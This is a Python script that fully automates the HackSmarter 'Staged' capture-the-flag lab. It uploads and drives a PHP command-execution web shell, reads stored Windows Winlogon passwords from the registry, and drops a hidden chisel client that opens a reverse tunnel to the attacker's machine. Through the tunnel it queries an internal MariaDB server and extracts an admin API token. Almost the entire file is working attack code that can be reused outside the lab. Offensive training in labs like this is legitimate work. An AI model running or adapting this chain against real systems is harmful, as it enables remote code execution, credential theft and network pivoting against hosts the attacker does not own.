#!/usr/bin/env python3
"""
boot2root.py - HackSmarter "Staged" end-to-end solve.

WHAT IT DOES
  Stage 1  Recon          web shell, tun0, web root, XAMPP passwords.txt
  Stage 2  Winlogon       DefaultUserName / DefaultPassword via reg query
  Stage 3  Pivot          uploads + launches chisel, reverse forward :13306
  Stage 4  Database       reads hacksmarter_db.final_config.admin_api_token

===========================================================================
 BEFORE YOU RUN - UPDATE /etc/hosts YOURSELF (THE SCRIPT DOES NOT DO IT)
===========================================================================
  The script never edits /etc/hosts and never asks for sudo. Add the lab
  hostnames by hand, using the IPs from YOUR session (they change on reset):

      sudo tee -a /etc/hosts <<'EOF'
      <WEB_IP>     web.hacksmarter
      <SQLSRV_IP>  sqlsrv.hacksmarter
      <DC_IP>      DC01.hacksmarter.local
      EOF

  Then confirm with:

      getent hosts web.hacksmarter sqlsrv.hacksmarter

  If web.hacksmarter does not resolve, the script stops and prints the exact
  lines it needs. web.hacksmarter is required on Kali; sqlsrv.hacksmarter is
  resolved by the Windows client, so on Kali it is only a convenience for
  your own manual checks.

REQUIREMENTS
  - Kali with curl, python3 and the VPN up (tun0)
  - PyMySQL: installed automatically with `pip --user` if missing; the
    `mysql` client is used as a fallback
  - chisel: the Linux server binary and the Windows client are downloaded
    automatically (v1.13.1) into a temp directory if they are not present

USAGE
  python3 boot2root.py          # resume: skips stages whose out/ file exists
  python3 boot2root.py --reset  # wipe out/ and run all four stages again

EVIDENCE
  out/step1_recon.txt  out/step2_creds.txt  out/step3_tunnel.txt  out/step4_flag.txt
  (out/ is gitignored - the live flag stays on your machine)
"""
import argparse
import gzip
import importlib
import os
import re
import shutil
import site
import socket
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request
import zipfile

# --------------------------------------------------------------------------- #
# constants
# --------------------------------------------------------------------------- #
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
OUT_DIR = os.path.join(BASE_DIR, "out")
TMP_DIR = os.path.join(tempfile.gettempdir(), "staged_boot2root")

WEB_HOST = "web.hacksmarter"
DB_HOST = "sqlsrv.hacksmarter"
SHELL_URL = "http://web.hacksmarter/hacksmarter/shell.php"
UPLOAD_URL = "http://web.hacksmarter/hacksmarter/upload.php"
UPLOADED_SHELL_URL = "http://web.hacksmarter/hacksmarter/uploads/shell.php"
WIN_UPLOAD_DIR = r"C:\xampp\htdocs\hacksmarter\uploads"
WIN_CHISEL = WIN_UPLOAD_DIR + r"\chisel.exe"
WINLOGON_KEY = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

SHELL_SOURCE = "<?php system($_GET['cmd']); ?>"

CHISEL_VERSION = "1.13.1"
CHISEL_WIN_URL = (
    "https://github.com/jpillora/chisel/releases/download/"
    "v{0}/chisel_{0}_windows_amd64.zip".format(CHISEL_VERSION)
)
CHISEL_LINUX_URL = (
    "https://github.com/jpillora/chisel/releases/download/"
    "v{0}/chisel_{0}_linux_amd64.gz".format(CHISEL_VERSION)
)
CHISEL_BIN = None  # resolved in preflight()

HOSTS_HELP = """\
{host} does not resolve. Add the lab hostnames to /etc/hosts BY HAND
(the script does not edit it and never asks for sudo). Use YOUR session's IPs:

    sudo tee -a /etc/hosts <<'EOF'
    <WEB_IP>     web.hacksmarter
    <SQLSRV_IP>  sqlsrv.hacksmarter
    <DC_IP>      DC01.hacksmarter.local
    EOF

Then check with:  getent hosts web.hacksmarter sqlsrv.hacksmarter
and run this script again.""".format(host=WEB_HOST)

BANNER_LINES = [
    r"   _____ _____  _      _____ ______ _____  ",
    r"  / ____|  __ \| |    / ____|  ____|  __ \ ",
    r" | (___ | |__) | |   | |  __| |__  | |  | |",
    r"  \___ \|  ___/| |   | | |_ |  __| | |  | |",
    r"  ____) | |    | |___| |__| | |____| |__| |",
    r" |_____/|_|    \_____/\_____|______|_____/ ",
]


# --------------------------------------------------------------------------- #
# terminal colours (disabled when piped or NO_COLOR is set)
# --------------------------------------------------------------------------- #
COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


def c(code, text):
    return f"\033[{code}m{text}\033[0m" if COLOR else text


def bold(text):
    return c("1", text)


def dim(text):
    return c("2", text)


def green(text):
    return c("32", text)


def yellow(text):
    return c("33", text)


def red(text):
    return c("31", text)


def cyan(text):
    return c("36", text)


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #
def out_path(name):
    return os.path.join(OUT_DIR, name)


def stage_done(name):
    p = out_path(name)
    return os.path.isfile(p) and os.path.getsize(p) > 0


def write_out(name, text):
    os.makedirs(OUT_DIR, exist_ok=True)
    with open(out_path(name), "w") as f:
        f.write(text)


def run(cmd, timeout=30, env=None):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, env=env)


def web_cmd(cmd, url=None, timeout=30, urllib_fallback=True):
    """Drive the PHP web shell; --data-urlencode handles spaces/quotes/backslashes."""
    target = url or SHELL_URL
    timed_out = False
    try:
        r = run(["curl", "-sG", target, "--data-urlencode", "cmd=" + cmd],
                timeout=timeout)
        if r.returncode == 0 and r.stdout:
            return r.stdout
    except subprocess.TimeoutExpired:
        timed_out = True
    if timed_out and not urllib_fallback:
        return ""
    try:
        u = target + "?cmd=" + urllib.parse.quote(cmd, safe="")
        with urllib.request.urlopen(u, timeout=timeout) as resp:
            return resp.read().decode(errors="replace")
    except Exception as exc:  # noqa: BLE001
        return "ERROR: " + str(exc)


def port_open(host, port, timeout=2):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def get_tun0_ip():
    r = run(["ip", "-4", "addr", "show", "tun0"])
    m = re.search(r"inet\s+(\d+\.\d+\.\d+\.\d+)/", r.stdout)
    if r.returncode != 0 or not m:
        raise RuntimeError("tun0 has no IPv4 address - is the HackSmarter VPN connected?")
    return m.group(1)


def parse_creds():
    txt = open(out_path("step2_creds.txt"), errors="replace").read()
    user = re.search(r"DefaultUserName\s*:\s*(\S+)", txt).group(1)
    pw = re.search(r"DefaultPassword\s*:\s*(\S+)", txt).group(1)
    return user, pw


def detail(label, value):
    print(f"      {c('90', '·')} {label:<13} {value}")


def print_section(title):
    print()
    print(c("36", "[*]") + " " + bold(title))


def print_stage(n, title):
    print()
    print(c("36", f"[{n}/4]") + " " + bold(title))


def skip_if_done(name):
    if not stage_done(name):
        return False
    if name == "step4_flag.txt":
        if "FLAG{" not in open(out_path(name), errors="replace").read():
            return False
    detail("status", f"already complete ({name}) - skipping (use --reset to rerun)")
    return True


# --------------------------------------------------------------------------- #
# preflight
# --------------------------------------------------------------------------- #
def probe_shell(url):
    out = web_cmd("whoami", url=url, timeout=15).strip()
    if "j.smith" in out.lower() or "ec2amaz" in out.lower():
        return out
    return None


def ensure_shell():
    """Make sure a working web shell exists; upload our own if the lab one is gone."""
    global SHELL_URL
    who = probe_shell(SHELL_URL)
    if who:
        return "lab shell", who
    who = probe_shell(UPLOADED_SHELL_URL)
    if who:
        SHELL_URL = UPLOADED_SHELL_URL
        return "uploads/shell.php", who

    os.makedirs(TMP_DIR, exist_ok=True)
    tmp = os.path.join(TMP_DIR, "shell.php")
    with open(tmp, "w") as f:
        f.write(SHELL_SOURCE)
    r = run(["curl", "-s", "-m", "60", "-F", "fileToUpload=@" + tmp, UPLOAD_URL], timeout=90)
    if "successfully uploaded" not in r.stdout and not probe_shell(UPLOADED_SHELL_URL):
        raise RuntimeError(
            "The lab web shell at /hacksmarter/shell.php is not responding and the "
            "fallback upload failed: " + r.stdout[:200]
        )
    SHELL_URL = UPLOADED_SHELL_URL
    who = probe_shell(SHELL_URL)
    if not who:
        raise RuntimeError("Uploaded a fallback shell but it is not responding: " + r.stdout[:200])
    return "uploaded uploads/shell.php", who


def resolve_chisel_server():
    """Find (or download) the Linux chisel binary used for `chisel server`."""
    global CHISEL_BIN
    found = shutil.which("chisel")
    if found:
        CHISEL_BIN = found
        return
    candidate = os.path.join(TMP_DIR, "chisel")
    if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
        CHISEL_BIN = candidate
        return
    print("      " + c("90", "·") + f" {'chisel':<13} " + yellow("not installed - downloading v" + CHISEL_VERSION))
    os.makedirs(TMP_DIR, exist_ok=True)
    gz = os.path.join(TMP_DIR, "chisel_linux.gz")
    r = run(["curl", "-sL", "--fail", "-o", gz, CHISEL_LINUX_URL], timeout=180)
    if r.returncode != 0 or not os.path.isfile(gz):
        raise RuntimeError(
            "Could not download chisel. Install it manually (`sudo apt install chisel`) "
            "or download " + CHISEL_LINUX_URL
        )
    with gzip.open(gz, "rb") as src, open(candidate, "wb") as dst:
        shutil.copyfileobj(src, dst)
    os.chmod(candidate, 0o755)
    CHISEL_BIN = candidate


def ensure_db_client():
    """Make sure PyMySQL is importable; fall back to the mysql CLI if it is not."""
    try:
        import pymysql
        return "pymysql " + getattr(pymysql, "__version__", "")
    except ImportError:
        pass
    print("      " + c("90", "·") + f" {'db client':<13} " + yellow("pymysql missing - running `pip install --user pymysql`"))
    base = [sys.executable, "-m", "pip", "install", "--user", "--quiet"]
    for extra in ([], ["--break-system-packages"]):
        try:
            run(base + extra + ["pymysql"], timeout=180)
        except Exception:  # noqa: BLE001
            continue
        usp = site.getusersitepackages()
        if usp not in sys.path:
            sys.path.append(usp)
        importlib.invalidate_caches()
        try:
            import pymysql
            return "pymysql " + getattr(pymysql, "__version__", "")
        except ImportError:
            continue
    if shutil.which("mysql"):
        return "mysql CLI fallback (PyMySQL not installed)"
    raise RuntimeError(
        "No database client available: install PyMySQL (`pip install --user pymysql`) "
        "or the mysql client."
    )


def preflight():
    print_section("Preflight")
    if not shutil.which("curl"):
        raise RuntimeError("curl is required on Kali: sudo apt install curl")
    try:
        ip = socket.gethostbyname(WEB_HOST)
    except socket.gaierror:
        raise RuntimeError(HOSTS_HELP)
    detail("hosts", f"{WEB_HOST} -> {ip}")
    try:
        socket.gethostbyname(DB_HOST)
    except socket.gaierror:
        print("      " + c("90", "·") + f" {'sqlsrv host':<13} " + yellow(
            "warning: sqlsrv.hacksmarter does not resolve on Kali (the Windows client resolves it)"))
    detail("tun0", get_tun0_ip())
    kind, who = ensure_shell()
    detail("web shell", f"{who}  ({kind})")
    resolve_chisel_server()
    detail("chisel server", CHISEL_BIN)
    detail("db client", ensure_db_client())


# --------------------------------------------------------------------------- #
# stage 1 - recon
# --------------------------------------------------------------------------- #
def stage1():
    print_stage(1, "Reconnaissance")
    if skip_if_done("step1_recon.txt"):
        return
    hosts = ""
    if os.path.isfile("/etc/hosts"):
        with open("/etc/hosts", errors="replace") as f:
            hosts = "\n".join(l.strip() for l in f if "hacksmarter" in l)
    tun0 = run(["ip", "-4", "addr", "show", "tun0"]).stdout.strip()
    whoami = web_cmd("whoami").strip()
    webroot = web_cmd(r"dir C:\xampp\htdocs\hacksmarter")
    uploads = web_cmd(r"dir " + WIN_UPLOAD_DIR)
    passwords = web_cmd(r"type C:\xampp\passwords.txt")
    write_out(
        "step1_recon.txt",
        "Stage 1 - Reconnaissance\n"
        "==================================================\n\n"
        "Web shell: " + SHELL_URL + "\n\n"
        "/etc/hosts entries containing 'hacksmarter':\n" + hosts + "\n\n"
        "tun0:\n" + tun0 + "\n\n"
        "whoami:\n" + whoami + "\n\n"
        "C:\\xampp\\htdocs\\hacksmarter:\n" + webroot + "\n\n"
        "uploads/:\n" + uploads + "\n\n"
        "C:\\xampp\\passwords.txt (red herring - root/no password is denied):\n" + passwords + "\n",
    )
    detail("whoami", whoami)
    detail("evidence", "out/step1_recon.txt")


# --------------------------------------------------------------------------- #
# stage 2 - Winlogon credentials
# --------------------------------------------------------------------------- #
def stage2():
    print_stage(2, "Winlogon credentials")
    if skip_if_done("step2_creds.txt"):
        return
    reg_user = web_cmd('reg query "' + WINLOGON_KEY + '" /v DefaultUserName')
    reg_pass = web_cmd('reg query "' + WINLOGON_KEY + '" /v DefaultPassword')
    user = re.search(r"DefaultUserName\s+REG_SZ\s+(\S+)", reg_user)
    pw = re.search(r"DefaultPassword\s+REG_SZ\s+(\S+)", reg_pass)
    method = "reg query via web shell"

    if not user or not pw:  # PowerShell fallback
        ps = (
            "powershell -NoP -Command \"Get-ItemProperty "
            "'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' "
            "| Select-Object DefaultUserName,DefaultPassword | Format-List\""
        )
        out = web_cmd(ps)
        user = user or re.search(r"DefaultUserName\s*:\s*(\S+)", out)
        pw = pw or re.search(r"DefaultPassword\s*:\s*(\S+)", out)
        method = "PowerShell Get-ItemProperty via web shell"

    if not user or not pw:
        raise RuntimeError("Could not read Winlogon credentials (tried reg query and PowerShell).")

    write_out(
        "step2_creds.txt",
        "Stage 2 - Winlogon Credential Extraction\n"
        "==================================================\n"
        "Source: HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\n"
        "Method: {0}\n\n"
        "DefaultUserName : {1}\n"
        "DefaultPassword : {2}\n".format(method, user.group(1), pw.group(1)),
    )
    detail("username", user.group(1))
    detail("password", pw.group(1) + "  " + dim("(both carets are part of it)"))
    detail("evidence", "out/step2_creds.txt")


# --------------------------------------------------------------------------- #
# stage 3 - chisel reverse tunnel
# --------------------------------------------------------------------------- #
def find_local_windows_chisel():
    for c in (
        os.environ.get("CHISEL_EXE"),
        os.path.join(BASE_DIR, "chisel.exe"),
        os.path.join(TMP_DIR, "chisel.exe"),
    ):
        if c and os.path.isfile(c):
            return c
    return None


def download_windows_chisel():
    zip_path = os.path.join(TMP_DIR, "chisel_win.zip")
    r = run(["curl", "-sL", "--fail", "-o", zip_path, CHISEL_WIN_URL], timeout=180)
    if r.returncode != 0 or not os.path.isfile(zip_path):
        raise RuntimeError("Failed to download the Windows chisel client: " + CHISEL_WIN_URL)
    with zipfile.ZipFile(zip_path) as z:
        z.extract("chisel.exe", TMP_DIR)
    return os.path.join(TMP_DIR, "chisel.exe")


def ensure_chisel_uploaded():
    listing = web_cmd(r"dir " + WIN_UPLOAD_DIR)
    if "chisel.exe" in listing:
        detail("chisel.exe", "already in uploads/ - skipping upload")
        return
    local = find_local_windows_chisel()
    if not local:
        print("      " + c("90", "·") + f" {'chisel.exe':<13} " + yellow("not found locally - downloading v" + CHISEL_VERSION))
        local = download_windows_chisel()
    detail("upload", f"upload.php <- {os.path.basename(local)} ({os.path.getsize(local) // 1024} KB)")
    r = run(["curl", "-s", "-m", "180", "-F", "fileToUpload=@" + local, UPLOAD_URL], timeout=200)
    if "successfully uploaded" not in r.stdout:
        raise RuntimeError("Upload of chisel.exe failed: " + r.stdout[:300])
    if "chisel.exe" not in web_cmd(r"dir " + WIN_UPLOAD_DIR):
        raise RuntimeError("chisel.exe is not visible in uploads/ after upload")
    detail("chisel.exe", "uploaded to " + WIN_CHISEL)


def start_chisel_server():
    if port_open("127.0.0.1", 8080):
        detail("chisel server", "already listening on :8080 - reusing")
        return
    log_path = os.path.join(TMP_DIR, "chisel_server.log")
    log = open(log_path, "w")
    subprocess.Popen(
        [CHISEL_BIN, "server", "-p", "8080", "--reverse"],
        stdout=log, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL,
        start_new_session=True,
    )
    for _ in range(30):
        time.sleep(0.3)
        if port_open("127.0.0.1", 8080):
            detail("chisel server", "listening on :8080 --reverse")
            return
    raise RuntimeError("chisel server did not start on :8080 - see " + log_path)


def launch_client(lhost):
    ps = (
        "powershell -NoP -Command \"Start-Process '" + WIN_CHISEL + "' "
        "-ArgumentList 'client','" + lhost + ":8080','R:13306:sqlsrv.hacksmarter:3306' "
        "-RedirectStandardOutput '" + WIN_UPLOAD_DIR + r"\cout.log' "
        "-RedirectStandardError '" + WIN_UPLOAD_DIR + r"\cerr.log' "
        "-WindowStyle Hidden\""
    )
    detail("launch", f"chisel client {lhost}:8080 R:13306:sqlsrv.hacksmarter:3306 (via web shell)")
    # The web shell may block while Start-Process spawns; that is expected.
    web_cmd(ps, timeout=10, urllib_fallback=False)


def good_client_log(text):
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    good = [l for l in lines if "Connecting" in l or ("Connected" in l and "Connection" not in l)]
    return "\n".join(good[-4:])


def build_tunnel():
    """Ensure the reverse tunnel is live and write out/step3_tunnel.txt."""
    lhost = get_tun0_ip()
    ensure_chisel_uploaded()
    start_chisel_server()
    if port_open("127.0.0.1", 13306):
        detail("tunnel", "127.0.0.1:13306 already up - reusing")
    else:
        launch_client(lhost)
        deadline = time.time() + 90
        while time.time() < deadline and not port_open("127.0.0.1", 13306):
            time.sleep(1.5)
        if not port_open("127.0.0.1", 13306):
            cerr = web_cmd(r"type " + WIN_UPLOAD_DIR + r"\cerr.log").strip()
            raise RuntimeError("Tunnel did not come up on 127.0.0.1:13306. Client log:\n" + (cerr[-800:] or "(empty)"))
        detail("tunnel", f"127.0.0.1:13306 -> sqlsrv.hacksmarter:3306  (via {lhost}:8080)")
    cerr = web_cmd(r"type " + WIN_UPLOAD_DIR + r"\cerr.log")
    good = good_client_log(cerr)
    write_out(
        "step3_tunnel.txt",
        "Stage 3 - Reverse Tunnel via Chisel\n"
        "==================================================\n\n"
        "1. chisel.exe delivered through upload.php (field fileToUpload) to:\n"
        "   " + WIN_CHISEL + "\n\n"
        "2. Kali chisel server:\n"
        "   chisel server -p 8080 --reverse\n\n"
        "3. Windows client started in place (hidden, logs redirected):\n"
        "   Start-Process '" + WIN_CHISEL + "' -ArgumentList "
        "'client','" + lhost + ":8080','R:13306:sqlsrv.hacksmarter:3306'\n\n"
        "4. Client log (" + WIN_UPLOAD_DIR + r"\cerr.log" + "):\n"
        + (good if good else "(tunnel was already established; no fresh client log)") + "\n\n"
        "5. Listener verification:\n"
        "   127.0.0.1:13306 -> sqlsrv.hacksmarter:3306 (TCP connect OK)\n",
    )
    detail("evidence", "out/step3_tunnel.txt")


def stage3():
    print_stage(3, "Reverse tunnel (chisel)")
    if skip_if_done("step3_tunnel.txt"):
        return
    build_tunnel()


# --------------------------------------------------------------------------- #
# stage 4 - MariaDB
# --------------------------------------------------------------------------- #
def read_final_config(user, pw):
    """Return (table_text, admin_api_token) using PyMySQL or the mysql CLI."""
    try:
        import pymysql
    except ImportError:
        r = run(
            ["mysql", "--skip-ssl", "-h", "127.0.0.1", "-P", "13306", "-u", user,
             "-p" + pw, "-t", "-e", "SELECT * FROM hacksmarter_db.final_config;"],
            timeout=40,
        )
        if r.returncode != 0:
            raise RuntimeError("mysql query failed: " + (r.stderr or r.stdout)[:400])
        m = re.search(r"admin_api_token\s*\|\s*(\S+)", r.stdout)
        return r.stdout.rstrip(), (m.group(1) if m else None)

    conn = pymysql.connect(
        host="127.0.0.1", port=13306, user=user, password=pw,
        database="hacksmarter_db", connect_timeout=15, read_timeout=15,
    )
    try:
        with conn.cursor() as cur:
            cur.execute("SELECT id, key_name, key_value FROM final_config;")
            rows = list(cur.fetchall())
    finally:
        conn.close()
    lines = ["id\tkey_name\tkey_value"]
    token = None
    for row in rows:
        lines.append("\t".join(str(x) for x in row))
        if row[1] == "admin_api_token":
            token = row[2]
    return "\n".join(lines), token


def stage4():
    print_stage(4, "Database - hacksmarter_db.final_config")
    if skip_if_done("step4_flag.txt"):
        return
    if not port_open("127.0.0.1", 13306):
        detail("tunnel", yellow("127.0.0.1:13306 is not listening - rebuilding it"))
        build_tunnel()
    user, pw = parse_creds()
    table_text, token = read_final_config(user, pw)
    if not token:
        raise RuntimeError("admin_api_token not found in hacksmarter_db.final_config")
    write_out(
        "step4_flag.txt",
        "Stage 4 - MariaDB / MySQL Extraction\n"
        "==================================================\n"
        "Target: hacksmarter_db.final_config (127.0.0.1:13306 -> sqlsrv.hacksmarter:3306)\n"
        "Credentials: {0} / {1}\n\n"
        "Query:\nSELECT * FROM hacksmarter_db.final_config;\n\n"
        "Output:\n{2}\n\n"
        "Extracted admin_api_token:\n{3}\n".format(user, pw, table_text, token),
    )
    detail("flag", yellow(bold(token)))
    detail("evidence", "out/step4_flag.txt")


# --------------------------------------------------------------------------- #
# banner + final box
# --------------------------------------------------------------------------- #
def print_banner():
    palette = ["36", "36", "94", "34", "35", "35"]
    print()
    for i, line in enumerate(BANNER_LINES):
        print(c(palette[i % len(palette)], line))
    print("  " + bold("HackSmarter · Staged") + dim("  —  upload → Winlogon → chisel pivot → MariaDB"))
    print("  " + dim("─" * 68))


def print_flag_box(flag):
    w = max(62, len(flag) + 10)
    if w % 2:
        w += 1
    side = "║"
    print()
    print("  " + green("╔" + "═" * w + "╗"))
    print("  " + green(side) + c("1;32", "FLAG CAPTURED".center(w)) + green(side))
    print("  " + green("╠" + "═" * w + "╣"))
    print("  " + green(side) + c("1;33", flag.center(w)) + green(side))
    print("  " + green("╚" + "═" * w + "╝"))
    print(dim("  evidence: out/step4_flag.txt  ·  gg — Staged is solved."))


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #
def main():
    parser = argparse.ArgumentParser(description='HackSmarter "Staged" end-to-end solve')
    parser.add_argument("--reset", action="store_true", help="delete out/ and run all four stages again")
    args = parser.parse_args()

    print_banner()
    os.makedirs(TMP_DIR, exist_ok=True)
    if args.reset and os.path.isdir(OUT_DIR):
        shutil.rmtree(OUT_DIR)
        print(yellow("  [*] --reset: wiped out/ - all four stages will run again"))

    try:
        preflight()
        stage1()
        stage2()
        stage3()
        stage4()
    except KeyboardInterrupt:
        print("\n" + red("[!] interrupted"))
        sys.exit(130)
    except Exception as exc:  # noqa: BLE001
        print("\n" + red("[!] ") + str(exc).replace("\n", "\n    "))
        sys.exit(1)

    txt = open(out_path("step4_flag.txt"), errors="replace").read()
    m = re.search(r"Extracted admin_api_token:\s*\n\s*(FLAG\{[^}]+\})", txt)
    flag = m.group(1) if m else None
    if not flag:
        m = re.search(r"FLAG\{[^}]+\}", txt)
        flag = m.group(0) if m else None
    if not flag:
        print(red("[!] out/step4_flag.txt exists but contains no FLAG{...} - rerun with --reset"))
        sys.exit(1)
    print_flag_box(flag)


if __name__ == "__main__":
    main()
